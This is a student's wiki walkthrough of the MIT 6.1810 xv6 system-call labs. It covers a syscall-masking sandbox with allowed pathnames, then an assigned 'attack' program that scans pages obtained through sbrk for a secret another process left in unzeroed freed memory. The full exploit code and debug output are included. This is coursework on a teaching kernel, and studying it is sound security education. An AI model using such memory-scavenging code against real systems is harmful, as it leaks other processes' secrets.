# Preface

This wiki page describes the implementation procedure of the lab assignments, also provides some further exploration for something interesting. You can access the original lab page [here](https://pdos.csail.mit.edu/6.1810/2025).

The document links directly to the actual code of xv6. Make sure you are in the correct branch when checking the code.

# Table of Contents

- [Lab: System Call](#labsyscall)

    -- [Sandbox a command](#labsyscallSandboxACommand)

    -- [Sandbox with allowed pathnames](#labsyscallSandboxWithAllowedPathnames)

    -- [Attack xv6](#labsyscallAttackXv6)


<a name='labsyscall'/>

# Lab: System Call

<a name='labsyscallSandboxACommand'/>

> **SANDBOX A COMMAND**
> 
> Ramen is god!!
> 
> ![ramenhokuto](https://github.com/user-attachments/assets/58f505bf-1bd7-4e16-bad4-d809a00f8914)
> Location: ラーメン北斗（吹田本店）〒565-0862 大阪府吹田市津雲台７丁目１

## Sandbox a Command
> ORIGINAL INSTRUCTIONS
> 
> In this assignment you will "sandbox" a process to restrict the system calls it can make. For example, one might sandbox a process to disallow opening files. You'll create a new `interpose` system call that will specify which system calls the kernel should reject from the calling process. `interpose` should take two arguments: an integer mask and a path. The mask's bits specify which system calls to reject. The second argument you will use in the next assignment and in this assignment it is always `"-"`. For example, in order for a process to prevent itself from using the open system call, it should call `interpose(1 << SYS_open, "-")`, where `SYS_open` is a syscall number from `kernel/syscall.h`. Your implementation should cause the mask to be inherited by children of fork, so that children inherit the parent's restrictions.
> 
> We've provided you with a `user/sandbox.c` user program that forks, calls `interpose()` in the child, and then execs a program in the child. When you're done implementing `interpose()`, you should see output like this:
> 
> ```shell
> $ sandbox 32768 - cat README
> cat: cannot open README
> $  
> ```
> 
> In this example, cat README is the command being sandboxed. 32768 is the mask of system calls to reject; in this example it is 1<<SYS_open. If your solution is correct, you should see "cat: cannot open README".
> 
> Your solution gets full points, if you pass the tests in grade-lab-syscall sandbox_mask:
> 
> ```shell
> $ ./grade-lab-syscall sandbox_mask
> == Test sandbox_mask == sandbox_mask: OK (1.5s) 
> ```
> 
> Some hints:
> 
> Add `$U/_sandbox` to `UPROGS` in `Makefile`
> 
> Run `make qemu` and you will see that the compiler cannot compile `user/sandbox.c`, because the user-space stubs for the interpose system call don't exist yet: add a prototype for interpose to `user/user.h`, a stub to `user/usys.pl`, and a syscall number to `kernel/syscall.h`. The `Makefile` invokes the perl script `user/usys.pl`, which produces `user/usys.S`, the actual system call stubs, which use the RISC-V `ecall` instruction to transition to the kernel. Once you fix the compilation issues, run `sandbox 32768 - cat README` in the xv6 shell; it will fail because you haven't implemented the system call in the kernel yet.
> 
> Add a `sys_interpose()` function in `kernel/sysproc.c` that implements the new system call by recording the mask argument in a new field in the `proc` structure (see `kernel/proc.h`). The functions to retrieve system call arguments from user space are in `kernel/syscall.c`, and you can see examples of their use in `kernel/sysproc.c`. Add your new `sys_interpose` to the `syscalls` array in `kernel/syscall.c`.
> 
> Modify `kfork()` (see `kernel/proc.c`) to copy the mask from the parent to the child process.
> 
> Modify the `syscall()` function in `kernel/syscall.c` to check if the system call must be rejected.


Our goal is to prevent a process and its child process from executing the certain system call when running `interpose(<mask>, <"-">)`.

- `mask` is `1 << SYS_systemcall`.

> Left shift is always logical (filled with zeroes). Right shift can be arithmetic or logical, depending on the signedness of the value.

Note that the `mask` is a bit mask, instead of a system call number. For example, `mask == (1 << SYS_open) || (1 << SYS_read)` will prevent both system call `open` and `read` from executing.

### Prepare the `proc`

We first need to add a new field in the `struct proc` to indicate masked system calls. It should be a `uint32` value.

```C
// Per-process state
struct proc
{
  struct spinlock lock;
  /* Existing code ... */
  uint32 maskedSyscall; // system call bit mask
};
```

### Prepare the Compilation

When the user program call `interpose()`, the program goes into stub to transfer to kernel. We should modify `Makefile` to include `sandbox` in compilation:

```makefile
UPROGS=\
	$U/_cat\
    # Existing code ...
	$U/_sandbox
```

Add declaration in `user.h`:

```C
// system calls
int fork (void);
/* Existing code ... */
int interpose (int, char *);
```

Add an entry in `usys.pl`:

```perl
# Existing code ...
entry("getpid");
entry("sbrk");
entry("pause");
entry("uptime");
entry("freemem");
entry("interpose");
```

Add a new system call number in `systemcall.h`:

```C
/* Existing code ... */
#define SYS_close 21
#define SYS_freemem 22
#define SYS_interpose 23
```

### Implement the System Call

Implement the function `sys_interpose(void)` in `sysproc.c`:

```C
uint64
sys_interpose (void)
{
  struct proc *p = myproc ();
  int mask;

  argint (0, &mask);

  p->maskedSyscall = mask;
  return 0;
}
```

The function first acquires the argument `mask`, and then records it into the process's state.

### Modify `kfork` in `/kernel/proc.c` to Enable Child Process Heritage

```C
// Create a new process, copying the parent.
// Sets up child kernel stack to return as if from fork() system call.
int
kfork(void)
{
  int i, pid;
  struct proc *np;
  struct proc *p = myproc();

  /* Existing code ... */

  // copy saved user registers.
  *(np->trapframe) = *(p->trapframe);

  // copy masked system call to run
  np->maskedSyscall = p->maskedSyscall;

  /* Existing code ... */

```

The new line enables the child process to hold the same masked system call number as the parent process.

### Add a Validation in `syscall.c`

The stub (assembly generated by `usys.pl`) will call `ecall` with system call number stored in `a7`, and then the program jumps to the `syscall(void)` in `/kernel/syscall.c` to proceed.

`syscall(void)` acquire the system call number in `a7` first, and then use the distribution table `syscalls[]` to navigate to the correct system call.

We should add the `sys_interpose` in the table too:

```C
// An array mapping syscall numbers from syscall.h
// to the function that handles the system call.
static uint64 (*syscalls[]) (void) = {
  [SYS_fork] sys_fork,           [SYS_exit] sys_exit,
  /* Existing code ... */
  [SYS_interpose] sys_interpose,
};
```

We should add a validation after this process. So that if a process interpose `interpose()` itself, the mask number of `interpose` will be written to the process first, and then the validation can prevent it from executing.

```C
void
syscall (void)
{
  int num;
  struct proc *p = myproc ();

  num = p->trapframe->a7;

  if (num > 0 && num < NELEM (syscalls) && syscalls[num])
    {
      // Check if the requesting system call is masked.
      if (((p->maskedSyscall >> num) & 1) == 1)
        {
          p->trapframe->a0 = -1;
          return;
        }
    /* Existing code ... */
```

Note that we set `p->trapframe->a0` to `-1` in order to return an error message instead of call `return -1` directly. That's because every system call is invoked by the trap handler `usertrap()` in `/kernel/trap.c`. For more details, check the [Systemcall Procedure in wiki page xv6 book](https://github.com/oraoraoraaa/MIT6.1810-Lab/wiki/xv6-Book#chapter2SystemcallProcedure).

And after the trap handler calling `syscall()`, it will run its own `prepare_return()`, which will read register values that `syscall()` written into when returning. And register `a0` records return value, setting it to `-1` indicates error.

<a name='labsyscallSandboxWithAllowedPathnames'/>

## Sandbox with allowed pathnames

> **ORIGINAL INSTRUCTION**
> 
> In this assignment you will extend the sandbox to allow masked open and exec system calls based on the pathname they use. The second argument of sys_interpose is the pathname allowed. If open or exec is masked but the pathname matches the allowed pathname, then these system calls should be allowed.
> 
> When you're done, you should see output like this:
> 
> ```bash
> $ sandbox 32768 README grep xv6 README
> xv6 is a re-implementation of Dennis Ritchie's and Ken Thompson's Unix
> Version 6 (v6).  xv6 loosely follows the structure and style of v6,
> xv6 is inspired by John Lions's Commentary on UNIX 6th Edition (Peer
> (kaashoek,rtm@mit.edu).  The main purpose of xv6 is as a teaching
> 
> $ sandbox 32768 README grep xv6 x
> grep: cannot open x
> ```
> In this example, the sandbox allows open calls that access README, but not any other file (e.g., x).
> 
> Your solution is correct if it passes the sandbox tests in make grade:
> 
> ```Shell
> $ make grade
> ...
> == Test sandbox_mask == 
> $ make qemu-gdb
> sandbox_mask: OK (9.5s) 
> == Test sandbox_fork == 
> $ make qemu-gdb
> sandbox_fork: OK (0.3s) 
> == Test sandbox_path == 
> $ make qemu-gdb
> sandbox_path: OK (1.1s) 
> == Test sandbox_most == 
> $ make qemu-gdb
> sandbox_most: OK (0.8s) 
> == Test sandbox_minus == 
> $ make qemu-gdb
> sandbox_minus: OK (1.1s) 
> ...
>   
> ```
> 
> Some hints:
> 
> - Modify sys_interpose() to remember the allowed pathname. argstr will be handy to retrieve the pathname. You can declare a buffer of size MAXPATH in the proc struct.
> 
> - If open or exec are masked, check if the pathname matches the allowed pathname. If so, allow the execution of those system calls.

Since this lab is simple and the instruction is clear, we would only emphasis a small detail when implementing it.

In `/kernel/syscall.c`, we should add another logic to check if the argument path matches the allowed path:

```C
/* Existing code ... */
  if (num > 0 && num < NELEM (syscalls) && syscalls[num])
    {
      // Check if the requesting system call is masked
      // Check allowed path for open and exec
      if ((num == SYS_open || num == SYS_exec)
          && ((p->maskedSyscall >> num) & 1))
        {
          char buf[MAXPATH];
          argstr (0, buf, MAXPATH);
          if (!strncmp (buf, p->allowedPath, MAXPATH))
            {
            }
          else
            {
              p->trapframe->a0 = -1;
              return;
            }
        }

      // Use num to lookup the system call function for num, call it,
      // and store its return value in p->trapframe->a0
      p->trapframe->a0 = syscalls[num]();
    }
/* Existing code ... */
```

Note that the `argstr` function should read the first argument here. That's because for `open(path, ...)` and `exec(path, ...)`, the first argument is the pathname.

It's different from the case `interpose(mask, path)`, where the first argument is the mask (an integer), and the second argument is the pathname, so in `/kernel/sysproc.c`, we use `argstr(1, path, MAXPATH)`.

```C
uint64
sys_interpose (void)
{
  struct proc *p = myproc ();
  int mask;
  char buf[MAXPATH];

  argint (0, &mask);
  argstr (1, buf, MAXPATH);

  p->maskedSyscall = mask;
  strncpy (p->allowedPath, buf, MAXPATH);
  return 0;
}
```

<a name='labsyscallAttackXv6'/>

## Attack xv6

> **ORIGINAL INSTRUCTION**
> 
> The xv6 kernel isolates user programs from each other and isolates the kernel from user programs. As you saw in the above assignments, an application cannot directly call a function in the kernel or in another user program; instead, interactions occur only through system calls. However, if there is a bug in the kernel's implementation of a system call, an attacker may be able to exploit that bug to break the isolation boundaries. To get a sense for how bugs can be exploited, we have introduced a bug into xv6 and your goal is to exploit that bug to steal a secret from another process.
> 
> The bug is that the call to `memset(mem, 0, sz)` in `uvmalloc()` in `kernel/vm.c` to clear a newly-allocated page is omitted when compiling this lab. Similarly, when compiling `kernel/kalloc.c` for this lab the two lines that use memset to put garbage into free pages are omitted. The net effect of omitting these 3 lines (all marked by `ifndef LAB_SYSCALL`) is that newly allocated memory retains the contents from its previous use. Thus an application that calls `sbrk()` to allocate memory may receive pages that have data in them from previous uses. Despite the 3 deleted lines, xv6 mostly works correctly; it even passes most of usertests.
> 
> `user/secret.c` writes a secret string in its memory and then exits (which frees its memory). Your goal is to add a few lines of code to `user/attack.c` to find the secret that a previous execution of `secret.c` wrote to memory, and to print the secret on a line by itself.
> 
> Your `attack.c` must work with unmodified xv6 and unmodified `secret.c`. You can change anything to help you experiment and debug, but must revert those changes before final testing and submitting.
> 
> The secret program takes the secret as an argument. You can test your attack program by running secret with some argument, then runing attack, and seeing whether attack prints exactly the argument passed to secret. Here's a successful run:
> 
> ```shell
> $ secret xyzzy
> $ attack
> xyzzy
> $
> ```
> 
> Depending on exactly how you implement your attack, you may need to run attack a second time in order for it to find the secret. The grader runs attack twice, just in case, and is satisfied if either produces the secret.
> 
> From outside xv6, you can use `./grade-lab-syscall` attack, or `make grade`, to see if your attack passes our tests. The secret strings that the tests generate are guaranteed to contain only digits and upper and lower case letters.
> 
> As with this example, bugs that do not directly affect correctness can sometimes be exploited to break security. Careful programming and extensive testing can reduce the number of bugs but can't guarantee their absence. xv6 has had bugs in the past, and probably has yet more undiscovered errors. Real kernels, which have much more code than xv6, have a long history of such bugs. For example, see the [public Linux vulnerabilities](https://www.opencve.io/cve?vendor=linux&product=linux_kernel) and [how to report vulnerabilities](https://docs.kernel.org/process/security-bugs.html).

### General idea

To fully understand what we need to do, we should understand how the memory hierarchy is organized and how memory allocation works in xv6.

### Understanding Memory Hierarchy and `sbrk()`

#### Physical vs Virtual Memory

In xv6, like most modern operating systems, there's a crucial distinction between **physical memory** and **virtual memory**:

- **Physical Memory**: The actual RAM hardware where data is stored. It's a finite resource shared among all processes and the kernel.
- **Virtual Memory**: An abstraction that gives each process the illusion of having its own private, contiguous address space. The hardware Memory Management Unit (MMU) translates virtual addresses to physical addresses using page tables.

Each process has its own page table, which maps its virtual addresses to physical addresses. This provides:
1. **Isolation**: Processes cannot access each other's memory
2. **Simplified addressing**: Each process sees a clean, contiguous address space starting from 0
3. **Efficient memory use**: Physical pages can be allocated on-demand

#### How `sbrk()` Works

The `sbrk()` system call is the primary way user programs grow their heap in xv6:

1. **Request**: A process calls `sbrk(n)` to grow its heap by `n` bytes
2. **Size calculation**: The kernel rounds `n` up to a page boundary (4096 bytes in xv6)
3. **Page allocation**: The kernel calls `kalloc()` to allocate physical pages from the free list
4. **Page table mapping**: The kernel maps the new physical pages into the process's virtual address space using `uvmalloc()`
5. **Return value**: `sbrk()` returns the previous heap end address (the start of the new allocation)

Normally, `uvmalloc()` would clear newly allocated pages with `memset()` to prevent data leakage. However, in this lab, that security measure is intentionally disabled, allowing us to read leftover data.

#### Memory Segment Layout

A process's virtual address space is divided into several segments, each serving a specific purpose:

```
┌─────────────────────────────────┐ ← 0xFFFFFFFF (high)
│         Kernel Space            │ ← Only kernel can access
├─────────────────────────────────┤ ← 0x80000000
│         Stack                   │ ← Grows downward
│           ↓                     │   - Function call frames
│                                 │   - Local variables
│                                 │   - Return addresses
├─────────────────────────────────┤
│                                 │
│         Free Space              │ ← Gap between stack and heap
│                                 │
├─────────────────────────────────┤
│           ↑                     │
│         Heap                    │ ← Grows upward via sbrk()
│    (malloc, sbrk allocations)   │   - Dynamically allocated data
│                                 │   - Grows at runtime
├─────────────────────────────────┤
│         BSS Segment             │ ← Uninitialized data
│   (Uninitialized globals)       │   - Zero-initialized at load
├─────────────────────────────────┤
│         Data Segment            │ ← Initialized data
│    (Initialized globals)        │   - Static and global variables
│                                 │   - Initialized at compile time
├─────────────────────────────────┤
│         Text Segment            │ ← Read-only code + constants
│    (Code + String Literals)     │   - Program instructions
│                                 │   - String constants like "This may help."
└─────────────────────────────────┘ ← 0x00000000 (low)
```

**What goes where:**

- **Text Segment**: Executable code and string literals (like `"This may help."` in our code)
- **Data Segment**: Initialized global and static variables (`int x = 10;`)
- **BSS Segment**: Uninitialized global and static variables (`int x;`) - automatically zeroed
- **Heap**: Dynamically allocated memory via `sbrk()` or `malloc()` - grows upward
- **Stack**: Function call frames and local variables - grows downward

#### The Exploitation Strategy

The bug in this lab is that physical pages aren't cleared when:
1. A process terminates and its pages are returned to the free list
2. A new process calls `sbrk()` and receives these "dirty" pages

When `secret` runs:
- Its string literal `"This may help."` lives in the **text segment**
- The secret string passed as argument gets copied to memory by the kernel
- When `secret` exits, its physical pages are freed but **not cleared**

When `attack` runs:
- It calls `sbrk()` to allocate a large heap region
- It may receive the same physical pages that `secret` used
- By scanning this heap memory, it can find remnants of `secret`'s data

This is the physical memory hierarchy of xv6:

```
┌─────────────────────────────────┐ ← High addresses (0xFFFF...)
│         Kernel Space            │
│    (OS kernel, drivers, etc.)   │
├─────────────────────────────────┤
│         User Space              │
│    (User programs run here)     │
├─────────────────────────────────┤
│         Device Memory           │
│    (Memory-mapped I/O)          │
├─────────────────────────────────┤
│         RAM                     │
│    (Main system memory)         │
└─────────────────────────────────┘ ← Low addresses (0x0000...)
```

As we can see, for user programs, we can only use the `User Space` section. For each process, they have their own virtual memory space:

```
┌─────────────────────────────────┐ ← 0xFFFFFFFF (high)
│         Kernel Space            │ ← Only kernel can access
├─────────────────────────────────┤ ← 0x80000000
│         Stack                   │ ← Grows downward
│           ↓                     │   (local variables, function calls)
├─────────────────────────────────┤
│                                 │
│         Free Space              │ ← Available for allocation
│                                 │
├─────────────────────────────────┤
│           ↑                     │
│         Heap                    │ ← Grows upward
│    (malloc, sbrk allocations)   │   (sbrk() allocates here)
├─────────────────────────────────┤
│         BSS Segment             │ ← Uninitialized global/static vars
├─────────────────────────────────┤
│         Data Segment            │ ← Initialized global/static vars
├─────────────────────────────────┤
│         Text Segment            │ ← Program code + string literals
└─────────────────────────────────┘ ← 0x00000000 (low)
```

When a process acquires memory for its data, the data is stored in different regions of the virtual memory space depending on its type. Virtual memory addresses are then mapped to physical memory pages through the process's page table.

In this lab, the system is designed to have a bug: it won't clear physical memory pages after a user process terminates, merely marking them as free. Therefore, the next process may get the old pages from the previous process, containing the exact data that was present when the previous process was running.

We will exploit this characteristic to find the `secret` left in the physical memory pages. We can do this in the following steps:

1. Deliberately require a large chunk of memory.
2. Search through the memory to look for what we want.

### Allocate a large chunk of memory

```C
  #define SIZE (64 * 4096)

  char *addr = sbrk (SIZE);

    if (addr == (char *)-1)
    {
      printf ("attack: sbrk failed, not enough memory\n");
      exit (1);
    }
```

We can use `sbrk()` to require memory from heap. This chunk of memory is `64 * 4096 = 262,144 bytes` large, spanning `64 pages`.

> This number is designed to be large enough to successfully find the secret, even if it requires running `attack` twice.

`sbrk()` will return the starting address of the newly allocated memory. If failed, it will return an address `-1`.

### Search through the memory to find matches

```C
#define SIZE (64 * 4096)
#define HELP_LENGTH 14

  for (int i = 0; i < SIZE - HELP_LENGTH; i++)
    {
      if (memcmp (&addr[i], "This may help.", HELP_LENGTH) == 0)
        {
          /* Do something ... */
        }
    }
```

We will search the chunk of memory byte by byte.

`memcmp()` will help us compare a specific length of memory. `This may help.` is `14` bytes, and the length is defined as a global variable `HELP_LENGTH`.

> Note that you can also compare `15` bytes in the `memcmp` (define HELP_LENGTH as 15). That's because the string we input and the string to be compared both include a null terminator. We are not counting the null terminator here.

```C
#define SIZE (64 * 4096)
#define HELP_LENGTH 14
#define MAXSTRLEN 256

for (int i = 0; i < SIZE - HELP_LENGTH; i++)
    {
      if (memcmp (&addr[i], "This may help.", HELP_LENGTH) == 0)
        {
          char buf[MAXSTRLEN] = { 0 };
          char *secret_ptr = &addr[i + 16];
          
          /* Existing code ... */
        }
    }
```

Once we find the helper string, we firstly declare and initialize a buffer `buf` to store the secret string. The size of this buffer is reasonably set in global variable `MAXSTRLEN`.

Then, we add `16` to `i` to mark the start of the probable secret string. Why `16`? The string `"This may help."` is 14 bytes, followed by a null terminator (`\0`) making it 15 bytes. Adding 1 more byte for alignment, we get 16 bytes offset to reach the location where the secret string begins.

```C
#define SIZE (8 * 4096)
#define HELP_LENGTH 14
#define MAXSTRLEN 256

for (int i = 0; i < SIZE - HELP_LENGTH; i++)
    {
      if (memcmp (&addr[i], "This may help.", HELP_LENGTH) == 0)
        {
          char buf[MAXSTRLEN] = { 0 };
          char *secret_ptr = &addr[i + 16];

          int len = 0;

          int unprintable_count = 0;
          int unprintable_location[MAXSTRLEN] = { 0 };
          
          for (int j = 0; j < MAXSTRLEN && (i + 16 + j) < SIZE; j++)
            {
              char c = secret_ptr[j];
              if (c == 0)
                {
                  break;
                }
              if (c >= 32 && c <= 126) // if printable
                {
                  buf[len++] = c;
                }
              else
                {
                  unprintable_location[unprintable_count++] = len;
                  buf[len++] = c;
                }
            }
        }
    }

```

We record the data byte by byte into the `buf`, until the `char` representation of it hits number `0`, which marks the end of string.

> Note that `c == 0` doesn't mean that `c == '0'`. It indicates that the integer representation (the hex value) of `c` equals `0`, instead of `c` holding the character `'0'` in it.

We add an array `int unprintable_location[MAXSTRLEN]` to log the location of unprintable characters. When encountering an unprintable character (`c < 32 || c > 126`), it would still be stored into the `buf`, but with its location logged.

> The range 32-126 in ASCII represents all printable characters: space (32) through tilde `~` (126). Characters below 32 are control characters (like newline, tab), and those above 126 are extended ASCII or non-standard characters.

### Print out the `buf`

```C

#define SIZE (8 * 4096)
#define HELP_LENGTH 14
#define MAXSTRLEN 256

for (int i = 0; i < SIZE - HELP_LENGTH; i++)
    {
      if (memcmp (&addr[i], "This may help.", HELP_LENGTH) == 0)
        {
          char buf[MAXSTRLEN] = { 0 };
          char *secret_ptr = &addr[i + 16];

          int len = 0;

          int unprintable_count = 0;
          int unprintable_location[MAXSTRLEN] = { 0 };
          
          for (int j = 0; j < MAXSTRLEN && (i + 16 + j) < SIZE; j++)
            {
              char c = secret_ptr[j];
              if (c == 0)
                {
                  break;
                }
              if (c >= 32 && c <= 126) // if printable
                {
                  buf[len++] = c;
                }
              else
                {
                  unprintable_location[unprintable_count++] = len;
                  buf[len++] = c;
                }
            }

            if (len == 0)
            {
              printf ("attack: keyword found but no printable data, try run "
                      "attack again\n");
              exit (0);
            }
          else if (unprintable_count != 0)
            {
              printf ("attack: WARNING, output contains %d unprintable "
                      "characters. Location at: ",
                      unprintable_count);
              for (int index = 0; index < unprintable_count; index++)
                {
                  printf ("%d ", unprintable_location[index]);
                }
              printf ("\n");
              buf[len] = 0;
              for (int k = 0; k < len; k++)
                {
                  printf ("%c", buf[k]);
                }
              printf ("\n");
              exit (0);
            }
          else
            {
              buf[len] = 0;
              for (int k = 0; k < len; k++)
                {
                  printf ("%c", buf[k]);
                }
              printf ("\n");
              exit (0);
            }
        }
    }

  printf ("attack: string not found, SIZE might be too small, or try run attack again\n");
  exit (0);

```

If `len == 0`, it means that after the string `"This may help.\0"`, there's another `\0`. There's no data to print. The reason why running `attack` again works will be discussed [below](#why-attack-needs-to-be-executed-twice).

If there's unprintable characters, we will first print out a warning and the logged location of unprintable characters in the string. Then, we do the normal print procedure.

The normal print procedure will print out the `buf` character by character, and then exit the program normally.

If the program walks through the whole for loop and finds nothing, an error message will be printed, indicating that this run of `attack` failed to find the string. This could either because the `SIZE` of allocated memory is too small, or the physical page allocated to this attack run simply doesn't contain the leftover data of `secret`.

### Why `attack` needs to be executed twice?

If you implement the program in the above way, you may find out that the first run of `attack` simply gives an output of `(null)`, and the second time will succeed. The image below demonstrates this phenomenon:

![WIKILabattackResult](https://github.com/user-attachments/assets/23ce58b8-48f7-4ab1-b242-1f5d0ea06ef1)

To understand what happened here, we insert the debugging code:

```C
#include "kernel/types.h"
#include "kernel/fcntl.h"
#include "user/user.h"
#include "kernel/riscv.h"

#define SIZE (64 * 4096)
#define HELP_LENGTH 14
#define MAXSTRLEN 256
#define DEBUGLEN 64

int
main (int argc, char *argv[])
{
  char *addr = sbrk (SIZE);

  if (addr == (char *)-1)
    {
      printf ("attack: sbrk failed, not enough memory\n");
      exit (1);
    }

  for (int i = 0; i < SIZE - HELP_LENGTH; i++)
    {
      if (memcmp (&addr[i], "This may help.", HELP_LENGTH) == 0)
        {
          char buf[MAXSTRLEN] = { 0 };
          char *secret_ptr = &addr[i + 16];
          int len = 0;
          int unprintable_count = 0;
          int unprintable_location[MAXSTRLEN] = { 0 };

          // Debug section
          printf ("DEBUG SECTION----------------------\n");
          printf ("Found marker at offset %d\n", i);
          printf ("Raw bytes at +16: ");
          for (int debug = i; debug < DEBUGLEN + i; debug++)
            {
              printf ("%x ", (unsigned char)addr[debug]);
            }
          printf ("\nASCII: ");
          for (int debug = i; debug < DEBUGLEN + i; debug++)
            {
              printf ("%c ", (unsigned char)addr[debug]);
            }
          printf ("\n");
          // Debug section ends

          for (int j = 0; j < MAXSTRLEN && (i + 16 + j) < SIZE; j++)
            {
              char c = secret_ptr[j];
              if (c == 0)
                {
                  break;
                }
              if (c >= 32 && c <= 126) // if printable
                {
                  buf[len++] = c;
                }
              else
                {
                  unprintable_location[unprintable_count++] = len;
                  buf[len++] = c;
                }
            }

          // Debug section
          printf ("Extracted %d characters\n", len);
          printf ("DEBUG SECTION ENDS----------------------\n");
          // Debug section ends

          if (len == 0)
            {
              printf ("attack: keyword found but no printable data, try run "
                      "attack again. If attack succeeded before, running it "
                      "again will also rise this error message\n");
              exit (0);
            }
          else if (unprintable_count != 0)
            {
              printf ("attack: WARNING, output contains %d unprintable "
                      "characters. Location at: ",
                      unprintable_count);
              for (int index = 0; index < unprintable_count; index++)
                {
                  printf ("%d ", unprintable_location[index]);
                }
              printf ("\n");
              buf[len] = 0;
              for (int k = 0; k < len; k++)
                {
                  printf ("%c", buf[k]);
                }
              printf ("\n");
              exit (0);
            }
          else
            {
              buf[len] = 0;
              for (int k = 0; k < len; k++)
                {
                  printf ("%c", buf[k]);
                }
              printf ("\n");
              exit (0);
            }
        }
    }

  printf ("attack: string not found, SIZE might be too small, or try run "
          "attack again\n");
  exit (0);
}

```

The code in the debug section will print the raw byte data (in hex) starting from the location of `"This may help."`, and also the `char` representation of it.

Running the code again, we get:

![WIKILabattackDebug](https://github.com/user-attachments/assets/11a86826-df31-449d-ad07-4377ef76cf78)

The `(null)` that prints is actually from the `printf()` function.

Looking at `/user/printf.c`, we can see the following two strings:

```C
static char digits[] = "0123456789ABCDEF";
/* Existing code ... */
s = "(null)";
```

This kind of strings are stored in a special region of memory space, so does the string in `attack.c`:

```C
if (memcmp (&addr[i], "This may help.", HELP_LENGTH) == 0)
```

The first run of `attack` actually hits its own string stored in the pages, and the second run hits the address space of previous `secret`.

If we make global variable `SIZE` a really big number, and then run the `attack` for multiple times, we will see that:

```shell
xv6 kernel is booting

hart 1 starting
hart 2 starting
init: starting sh
$ secret adfawdfa
$ attack
DEBUG SECTION----------------------
Found marker at offset 67888
Raw bytes at +16: 54 68 69 73 20 6D 61 79 20 68 65 6C 70 2E 0 0 28 6E 75 6C 6C 29 0 0 30 31 32 33 34 35 36 37 38 39 41 42 43 44 45 46 0 0 0 0 0 0 0 0 0 0 0 0 0 0 0 0 0 0 0 0 0 0 0 0 
ASCII: T h i s   m a y   h e l p .   ( n u l l )   0 1 2 3 4 5 6 7 8 9 A B C D E F                         
Extracted 6 characters
DEBUG SECTION ENDS----------------------
(null)
$ attack
DEBUG SECTION----------------------
Found marker at offset 33464336
Raw bytes at +16: 54 68 69 73 20 6D 61 79 20 68 65 6C 70 2E 0 0 61 64 66 61 77 64 66 61 0 0 0 0 0 0 0 0 0 0 0 0 0 0 0 0 0 0 0 0 0 0 0 0 0 0 0 0 0 0 0 0 0 0 0 0 0 0 0 0 
ASCII: T h i s   m a y   h e l p .   a d f a w d f a                                         
Extracted 8 characters
DEBUG SECTION ENDS----------------------
adfawdfa
$ attack
DEBUG SECTION----------------------
Found marker at offset 43928
Raw bytes at +16: 54 68 69 73 20 6D 61 79 20 68 65 6C 70 2E 0 0 0 0 0 0 0 0 0 0 44 45 42 55 47 20 53 45 43 54 49 4F 4E 2D 2D 2D 2D 2D 2D 2D 2D 2D 2D 2D 2D 2D 2D 2D 2D 2D 2D 2D 2D 2D 2D A 0 0 0 0 
ASCII: T h i s   m a y   h e l p .           D E B U G   S E C T I O N - - - - - - - - - - - - - - - - - - - - - - 
     
Extracted 0 characters
DEBUG SECTION ENDS----------------------
attack: keyword found but no printable data, try run attack again. If attack succeeded before, running it again will also rise this error message
$ attack
DEBUG SECTION----------------------
Found marker at offset 43928
Raw bytes at +16: 54 68 69 73 20 6D 61 79 20 68 65 6C 70 2E 0 0 0 0 0 0 0 0 0 0 44 45 42 55 47 20 53 45 43 54 49 4F 4E 2D 2D 2D 2D 2D 2D 2D 2D 2D 2D 2D 2D 2D 2D 2D 2D 2D 2D 2D 2D 2D 2D A 0 0 0 0 
ASCII: T h i s   m a y   h e l p .           D E B U G   S E C T I O N - - - - - - - - - - - - - - - - - - - - - - 
     
Extracted 0 characters
DEBUG SECTION ENDS----------------------
attack: keyword found but no printable data, try run attack again. If attack succeeded before, running it again will also rise this error message
$ 

```

Let's analyze what happened in each run:

**First `attack` run:**
- Found marker at offset `67888`
- Raw bytes at `+16` show: `28 6E 75 6C 6C 29` which translates to ASCII `(null)`
- This is followed by `30 31 32 33...` (`0123456789ABCDEF`), which is the `digits` array from `printf.c`
- **Result**: `attack` found its own text segment strings, not the secret

**Second `attack` run:**
- Found marker at offset `33464336` (much further in memory)
- Raw bytes at `+16` show: `61 64 66 61 77 64 66 61` which translates to ASCII `adfawdfa`
- **Result**: Successfully found the secret from the previous `secret` process!

**Third and fourth `attack` runs:**
- Found marker at offset `43928`
- Raw bytes at `+16` show only null bytes (`0 0 0 0...`) followed by `44 45 42...` (`DEBUG SECTION...`)
- This is finding the debug string from the previous `attack` run
- **Result**: No printable data after the marker, so `len == 0`

#### Understanding the Memory Reuse Pattern

This demonstrates the core exploitation mechanism:

1. **Why the first run often fails**: When `attack` first runs, it allocates heap memory via `sbrk()`. Due to memory allocation patterns, it may receive pages that either:
   - Were never used before (contain zeros or random data)
   - Contain `attack`'s own text segment strings that got paged in
   
2. **Why the second run often succeeds**: After the first `attack` terminates, its pages are freed. When the second `attack` runs and calls `sbrk()`, it has a higher chance of receiving the physical pages that `secret` used, because:
   - The first `attack` "churned" the memory pool
   - Physical pages from `secret` are now more likely to be allocated
   - The memory allocator may follow a pattern that makes reuse more likely

3. **Why subsequent runs may fail again**: Once `attack` succeeds and finds the secret, running it again may cause it to find its own previous debug output strings instead of the secret, since those are now the most recently freed pages.

This behavior illustrates an important security principle: **memory must be explicitly cleared** when freed, or sensitive data can leak between processes. The bug in this lab (omitting `memset()` calls) creates exactly this vulnerability.